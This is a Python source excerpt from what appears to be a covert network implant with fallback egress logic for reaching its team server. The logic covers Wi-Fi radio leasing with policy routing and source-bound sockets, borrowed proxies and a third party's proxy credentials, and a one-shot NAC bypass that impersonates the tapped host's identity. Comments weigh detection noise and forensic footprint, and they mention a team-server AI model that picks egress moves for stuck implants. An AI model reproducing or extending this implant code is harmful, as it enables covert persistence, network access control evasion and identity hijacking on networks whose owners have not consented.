        return ("[error] Not using this implant's own radio: %s. %s the rung "
                "could have taken has been rolled back, the kernel reports "
                "nothing of this rung's left on %s, and it is %s%s.%s%s"
                % (problem,
                   "Every step" if clean else "Not every step",
                   iface, "up" if up else "down",
                   "" if downed else
                   ", which this process did not change",
                   about_the_table, self._radio_also(refused)),
                clean)

    def _way_out_bind(self, address: str) -> None:
        """Pin every socket this implant opens to `address`, or unpin them.

        The other half of the radio rung's scoped route. `ip rule from
        <address>` matches only packets whose source is that address, and
        a locally-generated connection has no source until it is bound --
        so the rule and the route were unreachable and the rung changed
        nothing while reporting that it had.

        **A path change invalidates a proxy chosen for the old path**, and
        that was a defect: this carried `proxies` and `headers` across,
        so an implant that had borrowed the host's proxy at rung 2 -- an
        RFC1918 address on the *tapped* network, by construction -- went
        on posting to it from the radio's address, over a table-100 route
        on which it does not exist. Rung 2 crosses at one hour dark and
        rung 3 at five, so "borrow, then radio" is the ordinary climb:
        the reversible rung poisoned the rung above it, nothing ever
        delivered, nothing unbound, and the next step was the
        irreversible one. Worse on an open guest SSID, which hands out
        the same private space: if anything answers at that address, the
        implant offers it a third party's `Proxy-Authorization` -- the
        one thing `_HttpSession.headers`' own comment says must not leave
        the device.

        So the tapped path's proxy is **stashed, not carried**, and put
        back by the rollback that returns this implant to the tapped
        port. `trust_env` goes off with it: the environment's proxies are
        the host's network's too.

        The HTTP session is replaced rather than mutated, for the reason
        `_egress_select_proxy` gives: `_https_post` reads
        `_proxy_session` once into a local, so swapping the object cannot
        change an opener a request is in the middle of building.
        """
        previous = self._proxy_session
        session = None
        if address and not self._way_out_source:
            # Leaving the tapped port for the first time in this window.
            if previous is not None:
                self._way_out_tapped_path = (dict(previous.proxies),
                                             dict(previous.headers),
                                             previous.trust_env)
            self._way_out_source = address
            session = self._bound_session()
            session.trust_env = False
            # **A proxy on this host comes with us.** The reason to stash
            # the rest is that a proxy on the *host's network* is not
            # reachable from the radio's -- and `127.0.0.1` is reachable
            # from every path. On a `proxy.ntlm.enabled` build the
            # session's proxy *is* the local relay's listener, and
            # stashing it meant nothing went through the relay after rung
            # 3: the hop this rung carefully binds in
            # `_NtlmProxyRelay._connect_upstream` had nothing to carry,
            # and both docstrings described a configuration the bind had
            # just destroyed.
            if previous is not None:
                kept = {scheme: url for scheme, url in previous.proxies.items()
                        if self._is_loopback_base(url)}
                if kept:
                    session.proxies = kept
        elif not address and self._way_out_tapped_path is not None:
            # Back on the tapped port: its proxy was right there, and it
            # is this rung's business to leave the implant as it found it.
            proxies, headers, trust_env = self._way_out_tapped_path
            self._way_out_tapped_path = None
            self._way_out_source = ""
            session = self._bound_session()
            session.proxies = proxies
            session.headers = headers
            session.trust_env = trust_env
        elif address:
            # Already bound, and binding again: the ordinary case, since
            # no verb tests its own result. The stash is **not** touched
            # -- re-stashing what is in use now would leave the rollback
            # with nothing of the tapped path to put back.
            #
            # A proxy on *this host* is carried, for the reason the first
            # bind keeps one: `127.0.0.1` is reachable from every path,
            # and on a `proxy.ntlm.enabled` build it is the relay's own
            # listener. Dropping it here meant the relay was reconnected
            # for exactly one cycle and then lost -- so the upstream hop
            # two rounds of work went into binding carried nothing from
            # the second cycle on, which is the ordinary climb.
            self._way_out_source = address
            session = self._bound_session()
            session.trust_env = False
            if previous is not None:
                kept = {scheme: url for scheme, url in previous.proxies.items()
                        if self._is_loopback_base(url)}
                if kept:
                    session.proxies = kept
        else:
            # Unbinding with no stash: there was nothing of a tapped path
            # to keep, so this is the plain case of dropping the source.
            self._way_out_source = ""
            session = self._bound_session()
            if previous is not None:
                session.proxies = dict(previous.proxies)
                session.headers = dict(previous.headers)
                session.trust_env = previous.trust_env
        self._proxy_session = session
        # And the relay, on a build that has one. The session above
        # connects to `127.0.0.1` there -- the relay's own listener -- so
        # binding it alone left the hop that actually leaves the device
        # unbound, and the rung reported "this implant's own traffic only"
        # while HTTP went out of the dead tapped port. The same failure
        # round two found on rung 3 itself, on the one proxy
        # configuration nobody had checked.
        relay = self._ntlm_relay
        if relay is not None:
            relay.source_address = (address, 0) if address else None

    def _way_out_bind_socket(self, sock) -> None:
        """Bind a leg's own socket to the radio rung's lease. Raises nothing.

        `_bound_session` owns the invariant for everything that goes
        through `_HttpSession`, and `_dns_query` takes a `source` -- but
        the SMB and QUIC legs build raw sockets of their own, and they
        took no bind at all. Two of the four names in `_RESCUE_UPSTREAM`,
        both advertised in the README and both configured beside gsocket
        in the shipped yaml: on a build whose primary leg is either of
        them, rung 3 answered "this implant's own traffic only" and
        changed nothing about where that leg's packets went. That is
        round two's Critical -- a route with nothing bound to its source
        -- through two doors the one-owner fix never reached, because
        "every socket this implant opens" was a claim about one class
        read as a claim about the device.

        A bind that fails **fails the leg**, and that is deliberate: the
        lease may have gone while the leg was being built, and a socket
        that silently fell back to the kernel's choice would leave by the
        tapped port -- the port this rung exists to get off -- while the
        rung's own answer says otherwise. Both callers already run inside
        a `try` that turns an `OSError` into "this leg did not deliver",
        which is the honest reading and the one the operator can act on.
        """
        if not self._way_out_source:
            return
        sock.bind((self._way_out_source, 0))

    def _bound_session(self) -> "_HttpSession":
        """A fresh HTTP session that still leaves by the leased address.

        The invariant `_way_out_bind` installs has exactly one owner, and
        this is it: **while the radio rung holds a lease, every socket this
        implant opens for its own traffic leaves by that address.** Five
        places build a fresh session -- a proxy selected, a credential
        borrowed, a portal answered with no session yet, a direct retry
        after a proxy refused us, and the startup path -- and each of them
        set the one or two fields it cared about on a bare `_HttpSession`.
        Three of the five therefore dropped `source_address` silently,
        while `_way_out_source` went on claiming the bind and the rung's
        own log line went on saying "this implant's own traffic only": HTTP
        left by the dead tapped port, which is the failure the rung exists
        to end.

        Only the source address, and nothing else of the old session: the
        callers that reach for this are switching the path out, the cookie
        jar is state from the path being left behind, and `headers` may
        hold a third party's `Proxy-Authorization` -- which a direct retry
        must not carry to the team server. A field that must survive a
        path switch belongs here, where adding it reaches all five.

        The one deliberate exception is the loopback forward in
        `_https_post`, which builds a bare session: its peer is on this
        host, so no source rule of the rung's can ever match it and the
        bind would only pin it to a lease that may be dropped. The
        relay's own upstream hop is **not** an exception -- see
        `_way_out_bind`.
        """
        session = _HttpSession()
        session.verify = self.verify_ssl
        session.pin_sha256 = self.pin_sha256
        if self._way_out_source:
            session.source_address = (self._way_out_source, 0)
        return session

    def _radio_is_up(self, iface: str) -> bool:
        """Whether `iface` is **administratively** up, from sysfs.

        One read, so that the rollback can tell a step it took from a
        state it found.

        **`flags`, not `operstate`.** `operstate` is the *operational*
        state, and a station-mode radio has no carrier until it
        associates: measured, an administratively-up interface with no
        carrier reads `unknown` (a dummy) or `down` (a veth whose peer is
        down), which is indistinguishable from an interface nobody
        brought up. Both readings this method serves are about an
        administrative step -- "did this rung bring it up" and "is it up
        after the rollback asked for it to go down" -- and the rollback
        runs `iw dev <iface> disconnect` two commands before the second
        of them, which drops the carrier by itself. So an operator's own
        up-but-unassociated radio read as down and got downed, and a
        refused `ip link set <iface> down` read as a success. `IFF_UP`
        is 0x1 of the hex flags the kernel prints.

        **Unreadable answers "down"**, which is the direction that keeps
        the rollback's promise: it then undoes the step it is about to
        take, which is what the rung's own refusal sentence claims. The
        case this guard exists for -- an interface already up, carrying
        an operator's management address -- is one where sysfs *is*
        readable, because the interface exists; a path where this file
        cannot be read is not that case.
        """
        try:
            with open("%s/%s/flags" % (_RADIO_SYSFS, iface), "r") as handle:
                return bool(int(handle.read().strip(), 16) & 0x1)
        except (OSError, ValueError):
            return False

    def _radio_release(self, iface: str) -> bool:
        """End this rung's DHCP client and release its lease. Idempotent.

        Answers whether the command ran, because the sweep's rule-only
        branch *claims* it: that branch logged "the rule and this rung's
        own DHCP client was all there was to remove" without reading the
        status, so an orphaned client renewing on a guest SSID -- the
        residue this rung's own page builds its detection argument on --
        was reported as removed on a device where `dhclient` is not on
        the PATH. The acquire does not read it: there, a release that
        fails is one of the steps the install's own failure path
        handles.

        One owner, because two places need it: the acquire, which must
        not leave the previous attempt's daemon orphaned, and the
        rollback. `-sf /bin/true` because dhclient's own script answers a
        release with `ip -4 addr flush dev <iface>`, which would take an
        operator's management address with it -- the flush this project
        refuses everywhere else.
        """
        if not iface:
            return False
        self._radio_private()
        code, _output = self._radio_run(
            ["dhclient", "-r", "-cf", "/dev/null", "-sf", "/bin/true",
             "-lf", self._way_out_path(_WAY_OUT_RADIO_LEASE_NAME),
             "-pf", _WAY_OUT_RADIO_PID, iface])
        return code == 0

    def _radio_private(self) -> None:
        """Take dhclient's 0644 off the two files it writes.

        Called where they are *created*, which is both the acquire and
        the release: the release is reached first when the interface
        cannot be brought up or the association fails, and it creates an
        empty lease file of its own. Four call sites otherwise, and the
        first fix covered one of them.

        The directory is 0700 either way, so the cost was this page's own
        claim -- "0600 in a 0700 directory" -- and a claim about the
        forensic footprint is the one this design says has to be right.
        """
        for path in (self._way_out_path(_WAY_OUT_RADIO_LEASE_NAME),
                     _WAY_OUT_RADIO_PID):
            try:
                os.chmod(path, 0o600)
            except OSError:
                pass

    def _radio_table_route(self, installing: str
                           ) -> Tuple[Optional[str], bool]:
        """The route in this rung's table that `installing` will displace.

        Read before the install's `ip route replace`, which overwrites a
        route with the same **key** without saying so, and replayed by
        the rollback.

        **The key is not the device.** A route's key is its destination,
        its table, its metric and its tos -- so `ip route replace
        default via <router> dev <iface> table 100` takes *any*
        metric-less default in that table, on any interface. Measured:
        with `default via 10.0.0.1 dev e9` in table 100, the install on
        `d0` removed it and left a `metric 50` default beside it
        untouched. The first form of this ledger looked for a default
        whose device was the radio's, found none, and recorded nothing
        -- so the rollback, whose read-back asks only about addresses and
        rules, reported a clean interface with the operator's own route
        gone for the life of the deployment.

        So the reading is **device-blind and metric-matched**, which is
        the shape `nac_bypass._displaced_routes` arrived at after two
        forms that could not replay what they read; a multipath route's
        legs are joined onto it, because `ip` prints them on
        continuation lines and neither half is a spec `ip route replace`
        takes; and the status words `ip` prints and `replace` refuses
        are taken out.

        The joined spec **is** one `replace` takes, with one condition
        this docstring did not state and both callers got wrong: the
        table has to come *first*. `ip` parses left to right and a
        multipath spec runs to the end of the line, so an appended
        `table 100` is `Error: "nexthop" or end of line is expected
        instead of "table"` -- exit 255, measured. `_radio_replace` is
        the one writer of that order.

        Two things this docstring used to claim and the code does not
        do, both corrected here rather than built: `proto kernel` is
        **not** filtered -- a default route is never `proto kernel`,
        and the tokens are carried through, which is what makes the
        spec replayable -- and `expires NNNsec` is not handled, because
        `ip route show table <n>` does not print it for a FIB route.
        The comment beside the strip says so and the docstring
        contradicted it.

        A route identical to the one being installed is **not** recorded:
        a repeat of this rung is the ordinary case, and recording its own
        route made the rollback either put the rung's route back after
        saying it was gone, or warn that a route it had deleted itself
        was "displaced" and lost.

        The answer is `(displaced, already)`: `already` says the table
        held exactly the route about to be installed, which is the one
        state in which the rollback must **not** delete it by name --
        the route is then an operator's, and this rung only re-wrote it
        with the same words.
        """
        code, output = self._radio_run(
            ["ip", "route", "show", "table", self._RADIO_TABLE])
        if code != 0:
            if "does not exist" in output:
                # **A table the kernel says does not exist is empty**,
                # and that is the first deployment of every drop box:
                # `ip route show table 100` answers `Error: ipv4: FIB
                # table does not exist.` with **exit 2** until something
                # puts a route in it -- measured. Read as "could not be
                # asked", that refused every replay and kept every
                # record on exactly the devices with nothing in the
                # table to protect.
                return "", False
            # **`None`, not `""`.** The install treats either as "there
            # was nothing to displace", which is the safe direction
            # there -- it records nothing and deletes nothing. The
            # sweep's audit is the reader that needs the difference: a
            # table nobody could read is not a table with nothing in
            # it, and the trail is where that was said wrongly.
            return None, False
        entries = []                # type: List[str]
        for line in output.splitlines():
            spec = line.strip()
            if not spec:
                continue
            if spec.startswith("nexthop ") and entries:
                entries[-1] = "%s %s" % (entries[-1], spec)
            else:
                entries.append(spec)
        for spec in entries:
            parts = spec.split()
            # **`default` may be the second word.** `ip route show`
            # prints a typed route with its *type* first -- all eight
            # of `_RADIO_ROUTE_TYPES`, whose own comment carries the
            # measured table -- and each shares the key this install
            # writes: measured, `ip route add default via X
            # ... table 100` beside one answers `File exists`, and
            # `replace` destroys it. A fail-closed policy table is the
            # commonest reason to *have* table 100 ("if the VPN is down,
            # drop it"), and this reader skipped the one route the
            # install was about to take out: the kill-switch gone, the
            # record saying nothing was displaced, the operator's rule
            # falling through to `main` -- the tapped port -- and the
            # trail saying the rung rolled back cleanly. `ip route
            # replace blackhole default table 100` replays one.
            if not (parts[:1] == ["default"]
                    or (parts[:1] and parts[0] in _RADIO_ROUTE_TYPES
                        and parts[1:2] == ["default"])):
                continue
            # A different metric is a different key, so the install does
            # not touch it -- and **so is a different tos**, which this
            # docstring has named as part of the key since it was
            # written while the reader ignored it. Measured: `ip route
            # add default via X table 100 tos 0x04` sits beside a plain
            # default, `ip route show` prints the tos one **first**, and
            # `ip route replace default via Y dev Z table 100` leaves it
            # untouched. So an operator with a tos-scoped policy route
            # had it recorded as the displacement while their *real*
            # default -- the one the install actually overwrote -- was
            # never reached, never recorded, and gone.
            if "metric" in parts or "tos" in parts:
                continue
            # The status words `ip` prints and `replace` refuses:
            # measured, a carrier-down radio prints `linkdown` and the
            # whole spec is then refused. `expires NNNsec` is **not**
            # here, because `ip route show table <n>` does not print it
            # for a FIB route -- measured as well, after a round took
            # the IPv6 ruling from `nac_bypass` and applied it to a
            # reader that cannot see that token.
            spec = " ".join(word for word in parts
                            if word not in ("linkdown", "dead"))
            return ("", True) if spec == installing else (spec, False)
        return "", False

    @staticmethod
    def _radio_promote(iface: str, value: str) -> Optional[str]:
        """Set `promote_secondaries` for `iface`, answering its old value.

        `None` when the file cannot be read or written, which is the
        answer that stops the caller putting a value back it never took:
        the delete then runs with whatever the device had, which is the
        behaviour before this existed.

        Through `/proc` and not `sysctl -w`, because a device name with
        a dot in it cannot be addressed that way -- `nac_bypass` found
        that for `keep_addr_on_down` and this is the same reading one
        knob over.
        """
        path = _PROMOTE_SECONDARIES % iface
        try:
            with open(path, "r") as handle:
                before = handle.read().strip()
            if before != value:
                with open(path, "w") as handle:
                    handle.write("%s\n" % value)
            return before
        except (OSError, ValueError):
            return None

    def _radio_replace(self, spec: str) -> List[str]:
        """`ip route replace` for one spec in this rung's own table.

        **The table comes first.** Both replays appended it, and a
        multipath spec runs to the end of the line: `ip` parses left to
        right, so `replace default nexthop via A dev x nexthop via B dev
        y table 100` is `Error: "nexthop" or end of line is expected
        instead of "table"` -- exit 255, measured. So the one route
        shape this rung goes to the trouble of joining from `ip route
        show`'s continuation lines was the one shape it could never put
        back, and both call sites had the same defect because they were
        written twice.

        One place for the order, so there is one fact to get wrong.
        """
        return (["ip", "route", "replace", "table", self._RADIO_TABLE]
                + spec.split())

    def _radio_rule(self, verb: str, address: str) -> List[str]:
        """`ip rule <verb>` for one of this rung's own source rules.

        One place, because the priority is what tells this rung's rules
        from an operator's, and a caller that left it off would install a
        rule the rollback cannot find -- or delete one it should never
        have looked at.

        **A `del` matches more than it names**, and this is the residual
        rather than a guard: `ip rule del from <x> table 100 pref 29999`
        deletes an operator's `not from <x>` at the same table and
        priority -- measured, exit 0, rule gone -- because the kernel
        matches a rule whose selectors are a superset of the ones given.
        `_radio_marked` refuses to *read* a negated rule as this rung's,
        so the two halves disagree; closing it would mean reading the
        table before every delete and refusing when the only match is
        somebody else's, for a case that needs this rung's leased
        address to equal the address in an operator's negated rule at
        this rung's own priority in its own table. It is written down
        instead of guarded, and the same subset match applies to a
        richer selector (`fwmark`, `iif`) at that priority.
        """
        return ["ip", "rule", verb, "from", address,
                "table", self._RADIO_TABLE,
                "pref", self._RADIO_RULE_PREF]

    def _radio_addresses(self, iface: str) -> Optional[Dict[str, int]]:
        """`{address: prefix}` the kernel reports on `iface`, or None.

        None means the question could not be asked -- which is not the
        same answer as "none", and the rollback's sentence needs the
        difference: a reading that failed must not be reported as a
        clean interface.
        """
        code, output = self._radio_run(["ip", "-o", "addr", "show", "dev",
                                        iface])
        if code != 0:
            return None
        found = {}                  # type: Dict[str, int]
        for line in output.splitlines():
            parts = line.split()
            if "inet" not in parts:
                continue
            shown = parts[parts.index("inet") + 1]
            address, _, bits = shown.partition("/")
            if _is_ipv4(address) and bits.isdecimal():
                found[address] = int(bits)
        return found

    def _radio_installed(self, iface: str) -> Optional[List[Tuple[str,
                                                                  Optional[int]]]]:
        """Every `(address, prefix)` this rung has on `iface`, per the kernel.

        `None` means the question could not be asked, which is **not**
        the same answer as "none": the rollback's sentence rests on this
        reader, and an `ip` that is missing or a netlink call that fails
        was reported as a clean interface. The sibling reader
        `_radio_addresses` was written with that distinction in the same
        commit and this one was not.

        **Asked of the kernel and not of a file**, because every file
        version of this question has been wrong: `_radio_lease` returns
        the newest lease block, and `ip addr replace B` does not remove
        `A`, so a repeat that landed elsewhere left the first address and
        its source rule behind. Reading *every* lease block was the next
        attempt and is also wrong -- `dhclient` rewrites its database and
        keeps two blocks per interface, measured, so from the third
        attempt of a deployment the earliest addresses are not in the
        file at all.

        **And asked as a filter, not as a text match.** The question is
        which rules are this rung's, and the first form of this read
        every rule the host has and compared the `lookup` *word* against
        `100` -- which is iproute2's rendering, resolved through
        `/etc/iproute2/rt_tables` and `rt_tables.d`. Measured both ways:
        on a host where anything has named table 100, every rule prints
        `lookup guest`, this answered "none of these are mine", and the
        rollback left an address configured with its lease already
        released under a sentence saying every step had been undone. And
        the other way round, nothing reserves table 100 -- it is the
        number every policy-routing document uses for its example -- so
        an operator's own `ip rule add from <their address> table 100`
        on the radio was read as this rung's and deleted, which is the
        `addr flush` this rung refuses, reached from the rollback.

        `ip rule show table 100 pref 29999` asks the kernel to do the
        matching: the name cannot lie, and a rule at that priority in
        another table is not in the answer. See `_RADIO_RULE_PREF` for
        why the priority is there.

        A *negated* rule (`not from <x>`) is skipped rather than read:
        `parts.index("from") + 1` is an address either way, nothing here
        adds one, so a negated rule at this priority is somebody else's.

        The prefix comes from `ip addr show dev <iface>`, which is the
        kernel's answer too, so no prefix is ever guessed: an address the
        kernel reports none for answers `None`, and the rollback removes
        its rule without deleting an address at a length nobody said.
        """
        rules = self._radio_marked()
        if rules is None:
            return None
        if not rules:
            return []
        prefixes = self._radio_addresses(iface) or {}
        return [(address, prefixes.get(address)) for address in rules]

    def _radio_marked(self) -> Optional[List[str]]:
        """The addresses this rung's own rule names, per the kernel.

        The half of `_radio_installed` that needs no interface, because
        a source rule at this rung's priority in this rung's table is
        the mark this rung leaves and it names an *address*. The startup
        sweep reads it before it knows -- or can find out -- which
        device that address is on. `None` for "could not be asked",
        which is the distinction the whole rollback rests on.
        """
        found = []                  # type: List[str]
        code, output = self._radio_run(
            ["ip", "rule", "show", "table", self._RADIO_TABLE,
             "pref", self._RADIO_RULE_PREF])
        if code != 0:
            return None
        for line in output.splitlines():
            parts = line.split()
            if "not" in parts or "from" not in parts:
                continue
            candidate = parts[parts.index("from") + 1]
            if _is_ipv4(candidate) and candidate not in found:
                found.append(candidate)
        return found

    # ── Rung 4: take an identity, which this repository already does ──

    def _egress_identity(self) -> str:
        """Ask `main.py` to start the NAC bypass it already carries.

        A trigger and not an implementation: `software/nac_bypass.py`
        forwards EAPOL so the downstream device stays authenticated, learns
        its MAC, IP and the gateway's MAC from the bridge, and originates
        this implant's traffic under that identity. It ships disabled and
        runs as a component of `main.py`, which is a **different process**
        from this one -- so this writes one request file and that process
        acts on it.

        **One-shot per deployment.** A move that can turn the port off does
        not get retried on a hunch, however the arithmetic looks on the next
        cycle, and `_leg_recovered` deliberately does not re-arm it.

        **And one-shot across restarts of this process**, which is what the
        request file on the disk is for. The flag below starts from that
        file rather than from False, and this reads it again before writing:
        the record carries `taken` and `detail` once `main.py` has acted,
        which is the only durable statement that the bypass was started, so
        a second request must not overwrite it.

        **Pre-spent when the operator already enabled the bypass**: the
        identity was taken at boot, and offering the rung again would spend
        an attempt on something already done.
        """
        # The flag is **not** set here, only read. Setting it on the
        # refusal path cached the file's existence in memory, so an
        # operator who deleted the request file to re-arm the rung -- the
        # one way back, and the page says so -- found it still refused
        # until the beacon restarted. The file is the authority; the flag
        # is only what refuses when the write itself could not be made.
        if self._way_out_identity_spent or self._way_out_read(
                _WAY_OUT_IDENTITY_NAME, _WAY_OUT_STATE_VERSION) is not None:
            return ("[error] Not taking the host's identity: this implant "
                    "has asked once already, and the rung is once per "
                    "deployment -- it is the one move that can end this "
                    "implant's connectivity for good. Nothing was changed.")
        document = self._way_out_document()
        if document is None:
            return ("[error] Not taking the host's identity: there is no "
                    "fresh scout document, and whether the bypass is "
                    "already running is a fact only the scout reads. The "
                    "safe answer to an unknown is not to make the one "
                    "irreversible move. Nothing was changed.")
        if document.get("identity_pre_spent"):
            # **Both causes, because the scout publishes one bool for
            # two.** The field is true when `nac_bypass.enabled` is set
            # -- the identity was taken at boot -- *or* when a request
            # was made and taken in an earlier window. Naming only the
            # first told an operator whose `nac_bypass.enabled` is
            # false that their build's configuration said otherwise,
            # which is a sentence sending them to the wrong file. The
            # two are not usually distinguishable from here: the reader
            # above catches a request file this process can read, so
            # this branch is the one where it cannot and the published
            # fact is all there is.
            return ("[error] Not taking the host's identity: the scout "
                    "reports the rung already spent -- either this "
                    "build's nac_bypass.enabled is true and the identity "
                    "was taken at boot, or a request was made and taken "
                    "in an earlier window. Nothing was changed.")
        # **The radio rung goes first.** Rung 4's whole effect is on the
        # tapped port: `nac_bypass` rewrites what leaves `eth0` and `br0`
        # under the host's MAC. While rung 3 holds a lease every socket
        # this implant opens is pinned to the radio's address, so
        # `ip rule from <lease> table 100` matches and the traffic leaves
        # by `wlan0` -- the identity would be taken, the one-shot spent,
        # and not one byte of this beacon's traffic would use it. The two
        # rungs cannot both be the way out, and the one that cannot be
        # undone is the one that wins *here*. A rollback also puts the
        # tapped path's proxy back, which is where the implant is going.
        #
        # Nothing stops rung 3 running again afterwards, and that is
        # deliberate rather than overlooked: if the port was shut off by
        # the move, the identity is worthless and the radio is the only
        # thing left. The ladder is an order of *first* attempts, not a
        # one-way door.
        #
        # **But the request's bytes go down first.** The teardown below
        # is irreversible for this cycle -- the lease released, the
        # address removed, the association dropped, the client ended --
        # and the write that records the request came after it. So a
        # read-only `/opt` or a full disk took rung 3 away *and* failed
        # to ask for rung 4: `main.py` never saw a request, and the
        # implant had neither way out. Staging the document here leaves
        # only an `os.replace` inside one directory after the teardown,
        # which allocates nothing and cannot run out of space.
        #
        # An empty answer means the write could not be made, and then
        # the radio rung is left exactly as it is: the rung is not
        # spent, nothing is torn down, and the next cycle may find a
        # disk that works.
        staged = self._way_out_stage(_WAY_OUT_IDENTITY_NAME, {
            "version": _WAY_OUT_STATE_VERSION,
            "requested": time.time(),
            "stuck_cycles": self._stuck_cycles,
        })
        if not staged:
            return ("[error] Not taking the host's identity: the request "
                    "could not be written to %s, so main.py would never "
                    "see it -- and the radio rung would have been torn "
                    "down for a move nothing was going to make. Nothing "
                    "was changed, and the rung is not spent."
                    % self._way_out_path(_WAY_OUT_IDENTITY_NAME))
        rolled = ""
        if self._way_out_source:
            iface, _why = self._radio_iface()
            # The lease's own prefix, not the /24 every other guess would
            # make: `ip addr del <address>/24` fails on a /22 guest
            # network and leaves the address on the interface. The lease
            # file is where the rung recorded it -- and the rollback now
            # reads that file itself, because a caller added later forgot
            # to pass the prefix and deleted a /22 lease at /24.
            #
            # **And the sentence comes from the rollback's own answer**,
            # not from having called it: with the radio gone from sysfs
            # the rollback drops the bind and refuses the rest, and this
            # claimed in the verb's answer and in the trail that the rung
            # had been rolled back first.
            answer, done = self._radio_rollback_report(
                iface or "", self._way_out_source,
                "rung 4 takes the host's identity on the tapped port, so "
                "the radio rung's scoped route and source bind cannot stay")
            if done:
                rolled = (" The radio rung was rolled back first: this "
                          "rung's effect is on the tapped port, and a "
                          "source bind to the radio's lease would have "
                          "sent every socket past it.")
            elif iface is None:
                # The one shape this literal was written for, and the
                # only one it is true of: with no radio in sysfs the
                # rollback drops the bind and refuses every step, so an
                # address, an association and a client may indeed be on
                # an interface nothing here can name.
                rolled = (" The radio rung could not be rolled back: the "
                          "source bind was dropped, so this rung's traffic "
                          "will use the tapped port, but an address, an "
                          "association and a DHCP client may be left on "
                          "the radio -- the warning log says why.")
            else:
                # **And otherwise the rollback's own sentence**, because
                # `done` is False for **five** reasons and that literal
                # is true of one of them -- the four early returns plus
                # the final one, whose own answer is `not (up and downed)
                # and not refused and not left_mine and held is not
                # None`. Four, in this comment, until a review counted
                # them. A route the replay would not take
                # back, a device that is gone, a table that could not be
                # read: measured, each of those left an *empty* radio --
                # no rule, no address, no client -- and this told
                # whoever recovers the device to go looking for all
                # three, at the moment of the one irreversible move, in
                # the verb's answer and on the trail. The comment above
                # claimed this sentence came from the rollback's answer
                # while that answer was bound to `_answer` and thrown
                # away.
                # `split(sep, 1)[-1]` already answers the whole string
                # when the separator is absent, so the conditional that
                # stood here could not change the result. And `problem`
                # never carries a `". "` -- it is one clause, from one of
                # six call sites -- so the first separator is always the
                # one between the refusal and the rest.
                rolled = (" The radio rung's teardown did not finish: %s"
                          % answer.split(". ", 1)[-1])
        self._way_out_commit(_WAY_OUT_IDENTITY_NAME, staged)
        # The flag is set **only when the file is not there**, which is
        # the whole of what it is for: a read-only `/opt` or a full disk
        # must not turn the one irreversible move into one this implant
        # retries every cycle. Setting it on the ordinary path as well
        # cached the latch in memory, and then deleting the request file
        # -- which this page calls the one way back -- left the rung
        # refused until the beacon restarted.
        if self._way_out_read(_WAY_OUT_IDENTITY_NAME,
                              _WAY_OUT_STATE_VERSION) is None:
            logger.warning(
                "way out: rung 4's request could not be written to %s, so "
                "this process is the only thing that knows it was asked: "
                "the rung is spent until this beacon restarts, and "
                "main.py will not see the request at all",
                self._way_out_path(_WAY_OUT_IDENTITY_NAME))
            self._way_out_identity_spent = True
            # **And it is reported as the failure it is.** This fell
            # through to the success sentence below, so the attempt's log
            # line and the trail -- the one artefact meant to outlive the
            # window -- both said the implant had asked its main process
            # to take the host's identity, about the one irreversible
            # rung, while nothing had been asked. Whoever recovered the
            # device would have gone looking at `main.py`, `nac_bypass`
            # and the switch for a request that was never there, when the
            # cause is the state directory.
            return ("[error] Rung 4 was not requested: %s could not be "
                    "written, so main.py will never see the request. "
                    "Nothing was asked and no identity was taken -- but "
                    "the rung is spent until this beacon restarts, "
                    "because this process is now the only thing that "
                    "knows it tried.%s"
                    % (self._way_out_path(_WAY_OUT_IDENTITY_NAME), rolled))
        return ("Identity requested: the implant has asked its own main "
                "process to start nac_bypass, which forwards EAPOL and then "
                "originates this implant's traffic as the downstream host. "
                "Once per deployment.%s Not a test of the way out: the next "
                "check-in is" % rolled)

    # ── Deciding to get out, when nobody can be asked ──

    #
    # The three verbs above are what an operator, or the team server's
    # model through `try_egress`, sends a stuck implant. This is what the
    # implant does with them when the thing that decides cannot be
    # reached -- which is the case the rescue record exists to report, and
    # the one case where reporting it is not enough, because
    # `software/agent/tools/egress.py` sits on the far side of exactly the
    # connection being established.
    #
    # It is for that and nothing else. Four bounds, and not one of them
    # is in the configuration file:
    #
    #   * **the verbs are the three above.** A policy chooses from
    #     `EGRESS_VERBS` and orders it and cannot add to it, which is why
    #     `sleep` -- the one verb the server-side model reaches for on a
    #     stuck beacon -- is unavailable here: an implant that can slow
    #     its own check-ins with nobody to ask can talk itself into
    #     silence.
    #   * **not on the first stuck cycle.** The operator's decision: when
    #     the server can be reached, the server decides. See
    #     `_EGRESS_FIRST_ACTING_CYCLE`.
    #   * **one attempt per cycle, never a sweep** -- `egress.py`'s own
    #     rule, for its reason: a dozen attempts from a device
    #     impersonating an IP phone is louder than the single short query
    #     that reported the problem. The next cycle re-reads the evidence,
    #     which has changed if the attempt worked.
    #   * **a budget per stuck window**, after which this is silent and
    #     the rescue record does its job. Going quiet is not giving up: it
    #     is handing the decision back to a team server that can still act
    #     the moment DNS reaches it.
    #
    # **Nothing here reports upstream, and that is settled rather than
    # missing.** By the time the decider may act the rescue record has
    # been sent -- `_maybe_rescue` is one query per window -- so there is
    # no message left to attach the news to, and a second record would
    # make the rescue periodic, which `_beacon_loop`'s own comment records
    # as a defect that was measured and fixed. So each attempt writes one
    # line to this beacon's log, which the operator reads with the `cat`
    # verb once there is a connection, or on a recovered device. That is
    # the only state in which the detail could reach them anyway.

    # The stuck cycle from which an attempt may be made, counting the
    # cycle that discovers the outage as 1. **Two**, and it is the
    # operator's decision rather than a tuning value: acting on the first
    # would mean the implant always moved before the team server had even
    # been told it was stuck, and the two deciders racing on every drop.
    # One cycle has to have passed without an answer.
    #
    # A cycle on which the rescue could not even be *sent* is such a
    # cycle, and it is the one this feature exists for: with no DNS leg,
    # or a resolver that never answered, `_maybe_rescue` returns None
    # every cycle without sending anything, so no answer is ever coming.
    _EGRESS_FIRST_ACTING_CYCLE = 2

    # The verbs a build whose `c2.proxy.mode` is `none` can never use.
    # Not a second reading of that setting -- `_proxy_prohibited` is the
    # one that tests it, and each verb consults it itself, so the
    # prohibition binds tasking as well -- but the list of rules there is
    # no point carrying on such a build. `credential` is here because its
    # whole effect is to aim this implant at a proxy: it refused on
    # `_proxy_prohibited` as its very first act, and that refusal cost an
    # attempt of the window's budget every time a rule named it on such a
    # build -- which is exactly what dropping a rule at policy-read time
    # exists to prevent. See `_egress_usable`.
    _EGRESS_PROXY_VERBS = ("proxy", "rediscover", "credential")

    # The rung-2 verbs that need the scout to have found something. They
    # are not refused by `read_egress_policy` -- that reader cannot see
    # `c2.way_out` -- and the arithmetic lets rung 2 through on a build
    # with no scout, so without this a rule naming one fired every stuck
    # cycle, spent the whole budget on a refusal the build guarantees, and
    # suppressed the gsocket latch with it. Dropped here for exactly the
    # reason a proxy verb is dropped on a build that forbids proxies.
    _EGRESS_SCOUT_VERBS = ("credential", "portal")

